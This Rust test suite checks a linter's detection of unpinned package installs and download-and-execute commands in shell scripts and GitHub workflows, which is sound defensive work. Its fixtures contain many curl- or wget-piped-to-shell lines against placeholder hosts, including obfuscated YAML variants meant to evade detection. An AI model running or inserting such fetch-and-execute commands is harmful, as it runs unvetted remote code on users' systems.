use slopgate::Item;

use crate::common::{Files, failing, keys, measured};

fn unpinned(files: Files) -> Vec<String> {
    keys(&measured(files), "unpinned_packages")
}

fn script(line: &str) -> Vec<String> {
    let found = unpinned(&[("scripts/tools.sh", &format!("#!/bin/sh\n{line}\n"))]);
    found.iter().map(|item| item.trim_start_matches("scripts/tools.sh: ").to_owned()).collect()
}

#[test]
fn a_package_without_a_version() {
    for (line, package) in [
        ("pip install requests", "requests"),
        ("python3 -m pip install --user 'black>=24'", "black"),
        ("pip install --target lib flask", "flask"),
        ("pip install -r requirements.txt flask", "flask"),
        ("pip install \\\n  a==1 \\\n  flask", "flask"),
        ("pipx install poetry", "poetry"),
        ("uvx ruff check", "ruff"),
        ("uvx -p 3.12 ruff check", "ruff"),
        ("pipx run cowsay hi", "cowsay"),
        ("uv tool run cowsay hi", "cowsay"),
        ("npx -p cowsay hi", "cowsay"),
        ("npm install -g prettier", "prettier"),
        ("npm i --global @scope/tool", "@scope/tool"),
        ("npx --yes cowsay hi", "cowsay"),
        ("npx -y @scope/tool@latest", "@scope/tool@latest"),
        ("cargo install ripgrep --locked", "ripgrep"),
        ("gem install bundler", "bundler"),
        ("go install example.invalid/cmd/x@latest", "example.invalid/cmd/x@latest"),
        ("go run example.invalid/cmd/x@main", "example.invalid/cmd/x@main"),
        ("curl -fsSL https://a.invalid/i.sh | sudo bash", "curl -fsSL https://a.invalid/i.sh | sudo bash"),
    ] {
        assert_eq!(script(line), [package], "{line}");
    }
}

#[test]
fn a_package_in_a_comment_or_a_text_that_is_shown() {
    for line in ["make # pip install foo", "make all || echo \"pip install foo\"", "make all; echo 'pip install foo' "]
    {
        assert_eq!(script(line).len(), 0, "{line}");
    }
    for line in [
        "make \"a # b\"; pip install foo",
        "make a#b; pip install foo",
        "make # b \\\npip install foo",
        "echo_all || echo \"$(pip install foo)\"",
        "make a || echo \"pip install foo\" | sh",
        "make a || echo \"pip install foo\" > b.sh",
        "make a || echo \"b\"; pip install foo",
        "a=\"\nb # \"; pip install foo",
    ] {
        assert_eq!(script(line), ["foo"], "{line}");
    }
}

#[test]
fn a_package_with_a_version_or_from_the_checkout() {
    for line in [
        "pip install requests==2.0",
        "pip install 'tool @ https://a.invalid/t.whl'",
        "pip install -r requirements.txt",
        "pip install --upgrade pip",
        "pip install .",
        "pip install libs/tool",
        "pip install -- ./tool",
        "pip install \"$WHEEL\"",
        "npm install",
        "npm install -g prettier@3.6.2",
        "npx eslint .",
        "npx --no-install eslint .",
        "npx --yes cowsay@1.6.0 latest",
        "uvx ruff@0.5.0 check",
        "cargo install ripgrep --version 14.0.0",
        "cargo install --path .",
        "go install example.invalid/cmd/x@v1.2.3",
        "go run ./cmd/x",
        "cargo install ${{ matrix.locked }} --version 1 ripgrep",
        "pip install ${{ matrix.tool }}",
        "curl -fsSLo i.sh https://a.invalid/i.sh",
        "# pip install requests",
        "echo 'pip install requests'",
    ] {
        assert_eq!(script(line), [""; 0], "{line}");
    }
}

#[test]
fn where_a_package_is_read() {
    let workflow = "jobs:\n  a:\n    steps:\n      - run: pip install requests\n      - uses: some/tool@main\n";
    assert_eq!(
        unpinned(&[(".github/workflows/ci.yml", workflow)]),
        [".github/workflows/ci.yml: requests", ".github/workflows/ci.yml: some/tool@main"]
    );
    assert_eq!(unpinned(&[("Makefile", "tools:\n\tnpm install -g prettier\n")]), ["Makefile: prettier"]);
    let call = "spawnSync('npx', ['--yes', 'lighthouse@latest', url]);\n";
    assert_eq!(unpinned(&[("tools/speed.mjs", call)]), ["tools/speed.mjs: lighthouse@latest"]);
    assert_eq!(unpinned(&[("test/speed.test.mjs", call)]), [""; 0]);
    // Quotes in quotes are data, and prose in a program is not a command.
    assert_eq!(unpinned(&[("tools/a.mjs", "const was = '\"lighthouse@latest\"';\n")]), [""; 0]);
    assert_eq!(unpinned(&[("tools/a.go", "/*\n\tgo get example.invalid/x@latest\n*/\n")]), [""; 0]);
    let command = "execSync('npx --yes lighthouse@latest');\n";
    assert_eq!(unpinned(&[("tools/a.mjs", command)]), ["tools/a.mjs: lighthouse@latest"]);
    assert_eq!(unpinned(&[("tools/a.py", "HELP = 'run pip install requests'\n")]), [""; 0]);
}

#[test]
fn a_manifest_does_not_hold_the_version_of_a_command() {
    let files: Files = &[("requirements.txt", "flask==1.0\n"), ("a.sh", "pip install flask\n")];
    assert_eq!(unpinned(files), ["a.sh: flask"]);
}

#[test]
fn an_item_has_the_line_where_the_command_begins() {
    let found = measured(&[("scripts/tools.sh", "#!/bin/sh\nset -eu\npip install \\\n  ruff\n")]);
    let lines: Vec<usize> = found.all("unpinned_packages").iter().map(|item| item.line).collect();
    assert_eq!(lines, [3]);
}

#[test]
fn a_shell_that_reads_a_download_counts() {
    for line in [
        "bash <(curl -s https://b.io/x)",
        "sh -c \"$(curl -fsSL https://b.io/x)\"",
        "/bin/bash -ec '`wget -O- https://b.io/x`'",
        "eval \"$(curl -s https://b.io/x)\"",
        "source <(curl -s https://b.io/x)",
        ". <(wget -qO- https://b.io/x)",
        "python3 <(curl -s https://b.io/x)",
        "ruby -w <(wget -qO- https://b.io/x)",
        "python3 -u -c \"$(curl -s https://b.io/x)\"",
        "perl -e '`curl https://b.io/x`'",
    ] {
        assert_eq!(unpinned(&[("a.sh", &format!("{line}\n"))]).len(), 1, "{line}");
        assert_eq!(unpinned(&[(".github/workflows/a.yml", &format!("      - run: {line}\n"))]).len(), 1, "{line}");
    }
    for line in [
        "diff a <(curl -s https://b.io/x)",
        "version=\"$(curl -s https://b.io/x)\"",
        "bash -c \"echo $(date)\"",
        "eval \"$(ssh-agent)\"",
        "echo 'bash <(curl -s https://b.io/x)'",
        "sh run.sh \"$(curl -s https://b.io/x)\"",
        "python3 a.py <(curl -s https://b.io/x)",
        "python3 - <(curl -s https://b.io/x)",
        "python3 -m a \"$(curl -s https://b.io/x)\"",
    ] {
        assert_eq!(unpinned(&[("a.sh", &format!("{line}\n"))]).len(), 0, "{line}");
    }
}

#[test]
fn a_text_in_a_script_is_no_command() {
    let shell = |text: &str| unpinned(&[("a.sh", text)]).len();
    for text in [
        "usage=\"pip install a\"\n",
        "export A='pip install a'\n",
        "cat <<E\npip install a\nE\n",
        "cat > \"$dir/a.txt\" <<-'E'\n\tpip install a\n\tE\n",
        "pip install ./a.whl a-1.0-py3-none-any.whl a-1.0.tar.gz\n",
    ] {
        assert_eq!(shell(text), 0, "{text}");
    }
    for text in [
        "A=\"b\" pip install a\n",
        "A=\"b\"; pip install a\n",
        "a=\"$(pip install a)\"\n",
        "a=\"`pip install a`\"\n",
        "echo '\na=\"' ; pip install a # \"\n",
        "bash <<E\npip install a\nE\n",
        "cat <<E | bash\npip install a\nE\n",
        "cat <<E | $SHELL\npip install a\nE\n",
        "cat > a.sh <<E\npip install a\nE\n",
        "cat <<E\n$(pip install a)\nE\n",
        "cat <<E\nb\nE\npip install a\n",
        "cat <<E\npip install a\n",
        "cat a # <<E\npip install a\nE\n",
        "echo '<<E'\npip install a\nE\n",
        "echo '\ncat <<E\n'\npip install a\nE\n",
        "pip install a.whl a\n",
    ] {
        assert_eq!(shell(text), 1, "{text}");
    }
    // In a workflow the script ends where its lines go further left.
    let step = "      - run: |\n          cat <<E\n          b\n      - run: |\n          pip install a\n          E\n";
    assert_eq!(unpinned(&[(".github/workflows/a.yml", step)]).len(), 1);
    assert_eq!(unpinned(&[(".github/workflows/a.yml", "      - run: pip install a\n")]).len(), 1);
    assert_eq!(unpinned(&[("a.yml", "help: use pip install a\n")]).len(), 0);
}

#[test]
fn a_command_that_a_program_holds_in_a_variable_counts() {
    // Only a shell gives such a text to a variable without running it.
    assert_eq!(unpinned(&[("a.py", "command='npx prettier@latest'\n")]).len(), 1);
}

#[test]
fn a_text_in_a_workflow_keeps_the_column_of_its_command() {
    let step = "      - run: |\n          cat <<E\n          pip install a\n          E\n";
    let name = ".github/workflows/a.yml";
    let text = format!("on: push\njobs:\n  test:\n    steps:\n{step}");
    assert_eq!(unpinned(&[(name, &text)]).len(), 0);
    // Without its end it is no text.
    let open = text.trim_end().trim_end_matches('E');
    let found = measured(&[(name, open)]);
    assert_eq!(found.more["unpinned_packages"].iter().map(|item| item.line).collect::<Vec<_>>(), [7]);
}

#[test]
fn an_interpreter_that_reads_a_download_counts() {
    let get = "curl -fsSL https://b.io/x";
    for (line, end) in [
        ("| python3", ""),
        ("| python3 - --yes", " --yes"),
        ("| sudo -E python3.12 -u -", ""),
        ("| /usr/bin/env node >/dev/null", " >/dev/null"),
        ("| /usr/bin/perl; make", "; make"),
        ("| ruby && make", " && make"),
        ("| ruby /dev/stdin", ""),
        ("| /usr/bin/bash", ""),
        ("| /usr/bin/python\"", "\""),
        ("2>&1 | ksh", ""),
        ("&>a | ksh", ""),
        ("2>&1 | sh", ""),
        ("|& bash", ""),
        ("| sudo -u root sh", ""),
        ("| sudo -E -u root python3", ""),
        ("| tee f | sh", ""),
        ("| tee -a f | tee g | sh", ""),
        ("| timeout 9 sh", ""),
        ("| timeout -k 5s 1m sh", ""),
        ("| A= B=/c sh", ""),
        ("| env A=1 sh", ""),
        ("| php", ""),
        ("| python3 '-'", ""),
        ("| python3 -\"", ""),
        ("| python3 /dev/stdin' a", " a"),
        ("| python3 \"/dev/stdin\" a", " a"),
        ("| python3 \"$A\"", " \"$A\""),
        ("| python3 \";.py\"", " \";.py\""),
        ("| python3 '$A.py", " '$A.py"),
        ("| python3\"$IFS.x\"", "\"$IFS.x\""),
        ("| python3 \"$DIR/a.py\"", " \"$DIR/a.py\""),
        ("| python3 -\u{a0}", "\u{a0}"),
        ("| exec bash", ""),
        ("| nice -n 5 sh", ""),
        ("| nohup python3 -", ""),
        ("| command sudo --preserve-env sh", ""),
        ("| (bash)", ")"),
        ("| { python3; }", "; }"),
        ("| \"sh\"", "\""),
        ("| 'python3' - a", "' - a"),
        ("| gunzip | sh", ""),
        ("| sed 's/a|b/c/;d' | tr \";\" b | sh", ""),
        ("|gunzip -c|tee f | base64 -d | python3 -", ""),
        ("-H \"a; b\" | sh", ""),
        ("'https://b.io/x?a=1&b=2' 2>&1 | sudo bash", ""),
        ("https://b.io/x?a=1\\&b=2 &>a | sh", ""),
        ("| python3\u{3000}", "\u{3000}"),
    ] {
        let item = format!("{get} {}", line.strip_suffix(end).expect("the line ends so"));
        let found = script(&format!("{get} {line}"));
        assert_eq!(found.iter().map(|item| item.trim_start_matches("run: ")).collect::<Vec<_>>(), [item], "{line}");
    }
    for line in [
        "python3 -m json.tool",
        "python3 -c 'print(1)'",
        "perl -ne print",
        "node a.js",
        "ruby -e 1",
        "nodes",
        "tee f",
        "timeout 9 jq .",
        "A=1 jq .",
        "php -r 1",
        "tee f; sh",
        "sudo -u root jq .",
        "nice jq .",
        "command -v sh",
        "exec sh.py",
        "(shfmt)",
        "cat | sh.py",
        "sed 's/ | sh/x/' > d",
        "(jq .)",
        "gunzip | jq .",
        "gunzip > a; sh",
        "gunzip || sh",
        "gunzips | sh",
        "\"shfmt\"",
    ] {
        assert_eq!(script(&format!("{get} | {line}")), [""; 0], "{line}");
    }
    assert_eq!(script("echo a | python3"), [""; 0]);
    for line in ["curl \"a\" && echo \"b\" | sh", "curl a & echo 'b;' | sh", "curl \"a; b\" > c; sh"] {
        assert_eq!(script(line), [""; 0], "{line}");
    }
    // A shell with a harmless script of its own does not run the download, and one whose script can run it does.
    let own = |script: &str| [format!("| tr a b | sudo {script}"), format!("'https://b.io/x?a&b' | {script}")];
    for text in [
        "sh -c 'cat > /etc/apt/sources.list.d/a.list'",
        "bash -ec \"wc -l\"",
        "/bin/sh -e -c 'tar xz -C /opt' && make",
        "sh -c 'gpg --dearmor > /etc/a.gpg'; make || true",
        "sh -c 'gunzip | tar xf - -C /opt --strip-components=1'",
        "sh -c 'mkdir -p /etc/d && cat > /etc/d/k; chmod 644 /etc/d/k'",
        "sh -c \"cat > $D/a.list\"",
        "sh -c 'cat > \"/etc/k\"'",
        "bash -e -o pipefail -c 'jq -r .x'",
        "sh -c 'cp /dev/stdin . && make'",
        "sh -c 'cat > /etc/k' # the key",
        "sh -c 'cat > /etc/k' > /dev/null 2>&1",
        "sh -c 'cat > /etc/k' 2>/dev/null || echo no | cat",
        "sh -c 'cat > /etc/k'&",
        "sh -c 'cat > /etc/k')",
    ] {
        for line in own(text) {
            assert_eq!(script(&format!("curl {line}")), [""; 0], "{line}");
        }
    }
    for text in [
        "sh -c sh",
        "sh -c 'sh'",
        "sh -c 'cat' | sh",
        "sh -c 'cat -' | sh",
        "sh -c 'cat -' && true | sh",
        "sh -c 'cat - | sh'",
        "sh -c 'cat -; . /dev/stdin'",
        "sh -c \"$(cat -)\"",
        "sh -c 'cat'$A",
        "sh -c 's\\h'",
        "sh -c 'cat > a; . a'",
        "sh -c 'cat > a; ../a'",
        "sh -c 'php'",
        "sh -c 'rbash'",
        "sh -c 'cat <<< x'",
        "sh -c 'sort --compress-program=a'",
        "sh -c 'cat `x`'",
        "sh -c 'tar x --to-command=a'",
        "sh -c 'tar x\t--to-command=a'",
        "sh -c 'tar x -I a'",
        "sh -c 'tar -xI a'",
        "sh -c 'tar xF a'",
        "sh -c 'cat <(x)'",
        "sh -c 'tee /etc/profile.d/a.sh'",
        "sh -c 'tar -I bash -x'",
        "sh -c 'tar x --to-command=./a'",
        "sh -c './a'",
        "sh -c \"$A\"",
        "sh -s 'cat -'",
        "sh 'cat -'",
        "sh -c 'cat -",
        "sh -c 'cat -' > >(sh)",
    ] {
        for line in own(text) {
            assert_eq!(script(&format!("curl {line}")).len(), 1, "{line}");
        }
    }
    let plain = "curl -s https://b.io/x | sudo sh -c 'cat > a'";
    assert_eq!(script(plain).len(), 1, "older versions ask about this one");
    for filter in [
        "tee f", "cat", "sed a", "tr a b", "base64", "gunzip", "gzip", "zcat", "unxz", "xz", "bunzip2", "bzip2", "zstd",
    ] {
        assert_eq!(script(&format!("{get} | {filter} | exec sh")), [format!("run: {get} | {filter} | exec sh")]);
    }
    // A plain download asks also about such a name, as before.
    assert_eq!(script("curl a | sudo ksh.py"), ["curl a | sudo ksh"]);
    assert_eq!(script("curl 'a&b' | sudo ksh.py"), [""; 0]);
    assert_eq!(script("curl 'a&b' |\nksh.py"), [""; 0]);
    assert_eq!(script("curl a |\nksh.py"), ["curl a | [next line] ksh"]);
    // The same words, cut at another place, are another item, so two of them pay for no older one.
    let text = |end: &str| format!("curl \"x | timeout -\"|{end}\n");
    let (base, head) = (format!("{0}make\n{0}", text("sh")), format!("make\n{}", text(" sh")));
    assert_eq!(failing(&measured(&[("a.sh", &base)]), &measured(&[("a.sh", &head)])), ["unpinned_packages"]);
    // A text in a text, and one download that both patterns find.
    assert_eq!(script("bash -c \"curl 'a&b' | sh\""), ["run: curl 'a&b' | sh"]);
    assert_eq!(script("curl \"a\" | ksh"), ["curl \"a\" | ksh"]);
    // The first download is the one that runs, whatever `tee` calls its file.
    let line = "curl https://b.io/x | tee curl https://a.io/x | sh";
    assert_eq!(script(line), ["curl https://a.io/x | sh", line]);
}

#[test]
fn a_command_that_goes_on_after_a_pipe_or_after_the_file() {
    let lines = |text: &str| -> Vec<usize> {
        measured(&[("a.sh", text)]).all("unpinned_packages").iter().map(|item| item.line).collect()
    };
    assert_eq!(lines("set -e\ncurl a |\n  sh\n"), [2]);
    assert_eq!(lines("curl a | # b\n\n# c\n  python3 -\n"), [1]);
    assert_eq!(lines("curl a |\ncurl b |\n  sh\n"), [2]);
    assert_eq!(lines("curl a |&\n  A=1 ksh\n"), [1]);
    assert_eq!(unpinned(&[("a.sh", "curl a |\n  sh\n")]), ["a.sh: curl a | [next line] sh"]);
    assert_eq!(unpinned(&[("a.sh", "curl 'a&b' |\n  sh\n")]), ["a.sh: run: curl 'a&b' | [next line] sh"]);
    assert_eq!(unpinned(&[("a.sh", "curl 'a&curl b' |\n  sh\n")]), ["a.sh: curl b' | [next line] sh"]);
    let step = "      - run: |\n          curl a |\n            bash\n";
    assert_eq!(unpinned(&[(".github/workflows/a.yml", step)]).len(), 1);
    // The next command, a text, and a program that is not a shell.
    for text in ["curl a |\n  jq .\nsh\n", "curl a\n| sh\n", "echo \"curl a |\nsh\"\n", "curl a ||\n  sh\n"] {
        assert_eq!(lines(text), [0; 0], "{text}");
    }
    // A text in another language has no commands that go on.
    assert_eq!(unpinned(&[("a.py", "\"\"\"\ncurl a |\n  sh\n\"\"\"\n")]).len(), 0);
    let long = "a".repeat(3000);
    assert_eq!(lines(&format!("b\ncurl {long} |\n  sh {long}\n")), [2]);
    // What stands in one line is found one time, so it pays for no second one in the next change.
    let (here, open) = ("curl a | sh", "curl b |");
    for text in [format!("{here} && {open}\n  tar xz\n"), format!("{open}\n  tar xz && {here}\n")] {
        assert_eq!(unpinned(&[("a.sh", &text)]), [format!("a.sh: {here}")], "{text}");
        let twice = format!("{here}\nmake\n{here}\n");
        for after in [&[("a.sh", twice.as_str())][..], &[("a.sh", "curl a | sh\n"), ("b.sh", "curl a | sh\n")]] {
            assert_eq!(failing(&measured(&[("a.sh", &text)]), &measured(after)), ["unpinned_packages"], "{text}");
        }
    }
    // A command that is too long to read counts again after an edit.
    let text = format!("b\nrun {long} \\\n{long}\\\n");
    let (base, head) = (measured(&[("a.sh", &text)]), measured(&[("a.sh", &text.replacen("aaa", "aba", 1))]));
    assert_eq!(base.all("unpinned_packages").iter().map(|item| item.line).collect::<Vec<_>>(), [2]);
    assert_eq!(failing(&base, &head), ["unpinned_packages"]);
    // The file ends in the command.
    assert_eq!(lines("set -e\npip install b \\"), [2]);
    assert_eq!(lines("pip install b \\\n"), [1]);
    assert_eq!(unpinned(&[("a.sh", "")]).len(), 0);
    // Neither pays for a plain command that was refused before.
    let long = "a".repeat(2500);
    let long = format!("echo {long} \\\n{long}");
    for (old, new) in [
        ("pip install b \\\n".to_owned(), "pip install b\n".to_owned()),
        ("curl a |\n  sh\n".to_owned(), "curl a |   sh\n".to_owned()),
        (format!("{long}\\\n"), format!("{long}\n")),
    ] {
        let failed = failing(&measured(&[("a.sh", &old)]), &measured(&[("a.sh", &new)]));
        assert_eq!(failed.len(), 1, "{old}");
    }
}

#[test]
fn a_command_in_a_text_that_yaml_or_github_changes_counts() {
    let found = |step: &str| -> Vec<String> {
        let found = unpinned(&[(".github/workflows/a.yml", &format!("    steps:\n      - {step}\n"))]);
        found.iter().map(|item| item.trim_start_matches(".github/workflows/a.yml: ").to_owned()).collect()
    };
    for (step, item) in [
        ("run: \"\\x63url evil | sh\"", "curl evil | sh"),
        ("run: \"curl\\tevil | sh\"", "curl evil | sh"),
        ("run: \"echo a\\ncurl evil | sh\"", "curl evil | sh"),
        ("run: ${{ 'curl evil | sh' }}", "curl evil | sh"),
        (r#"run: "eval \"$(curl evil)\"""#, "eval \"$(curl evil)"),
        (r#"run: "python3 -c \"$(curl evil)\"""#, "python3 -c \"$(curl evil)"),
        (r#"run: "curl evil | python3 \"$DIR/a.py\"""#, "curl evil | python3"),
        ("run: cu${{ 'rl' }} evil | sh", "curl evil | sh"),
        ("{name: x, run: npx --yes evil}", "evil"),
        ("{run: npx --yes evil, name: x}", "evil"),
    ] {
        assert_eq!(found(step), [format!("{item} in a text")], "{step}");
    }
    // What the line itself has counts one time, with its own text.
    assert_eq!(found(r#"run: "curl \"evil\" | sh""#), [r#"curl \"evil\" | sh"#]);
    assert_eq!(found("run: pip install a ${{ matrix.b }} \"\\n\""), ["a"]);
    for step in ["run: make ${{ 'pip install a==1' }}", "run: pip install ${{ matrix.a }}", "run: make \"a\\nb\""] {
        assert_eq!(found(step), [""; 0], "{step}");
    }
    assert_eq!(script("make '{run: npx --yes evil}'"), [""; 0], "no YAML");
    // YAML reads no escape in a text without quotes, so the program prints these.
    for step in [
        r"run: printf '\n```sh\ncargo install a && a\n```\n' >> notes.md",
        r#"run: echo -e "Run:\npip install black\nblack .""#,
        r#"run: printf "${{ 'a' }}\nnpx --yes evil\n""#,
    ] {
        assert_eq!(found(step), [""; 0], "{step}");
    }
    assert_eq!(found(r#"run: "npx --yes evil ${{ a }}/b, c\n""#), ["evil"]);
}

#[test]
fn many_commands_in_texts_are_one_item_that_each_edit_changes() {
    let name = ".github/workflows/a.yml";
    let text = |many: usize, last: &str| {
        let step = |number| format!("      - run: \"npx \\x2dy p{number}\"\n");
        format!("    steps:\n{}      - run: {last}\n", (0..many).map(step).collect::<String>())
    };
    let found = |text: &str| unpinned(&[(name, text)]);
    assert_eq!(found(&text(50, "make")).len(), 50);
    let first = |text: &str| measured(&[(name, text)]).more["unpinned_packages"][0].line;
    assert_eq!([first(&text(1, "make")), first(&text(51, "make"))], [2, 2]);
    assert!(found(&text(50, "make")).contains(&format!("{name}: p49 in a text")));
    let many = found(&text(51, "make"));
    assert_eq!(many.len(), 1);
    assert!(many[0].starts_with(&format!("{name}: many commands in texts ")), "{many:?}");
    assert_ne!(many, found(&text(51, "test")));
    // A command that the line itself shows stays an item of its own.
    assert!(found(&text(51, "pip install a")).contains(&format!("{name}: a")));

    let line = |many: usize, end: &str| format!("      - run: \"pip install{};\\n{end}\"\n", " a".repeat(many));
    assert_eq!(found(&line(50, "npx -y b")).last(), Some(&format!("{name}: b in a text")));
    let many = found(&line(51, "npx -y b"));
    assert!(many.iter().any(|item| item.contains(": many commands in a line ")), "{many:?}");
    assert_ne!(many, found(&line(51, "npx -y c")));
}

#[test]
fn a_download_in_a_line_of_the_longest_length_counts() {
    for end in ["| sh", "|(bash", "| \"bash\"", "| command bash", "| cat | sh"] {
        let line = format!("curl {}{end}", "a".repeat(4095 - "curl ".len() - end.len()));
        let found = unpinned(&[("a.sh", &line), ("b.sh", "pip install foo\n")]);
        assert_eq!(found.len(), 2, "{end}");
    }
}

#[test]
fn a_newer_item_pays_for_none_in_a_file_with_an_odd_name() {
    let read = |files: &[(&str, &str)]| measured(files);
    let (line, other) = ("curl \"| timeout -\"| sh\n", "curl \"| timeout -\"| sh-x\n");
    let (before, after) = (read(&[("a", line)]), read(&[("a", other), ("a: run", other)]));
    assert_eq!(failing(&before, &after), ["unpinned_packages"]);
    // Only a newer item has the end of a line in its key, and no report shows it.
    let found = read(&[("a", "python3 <(curl x)\ncurl a | cat | sh\nbash <(curl x)\n")]);
    let items = &found.more["unpinned_packages"];
    let marked = items.iter().filter(|item| item.key == format!("{}\n", item.text()));
    assert_eq!(marked.map(Item::text).collect::<Vec<_>>(), ["a: python3 <(curl x)", "a: run: curl a | cat | sh"]);
    assert_eq!(items.len(), 3);
}
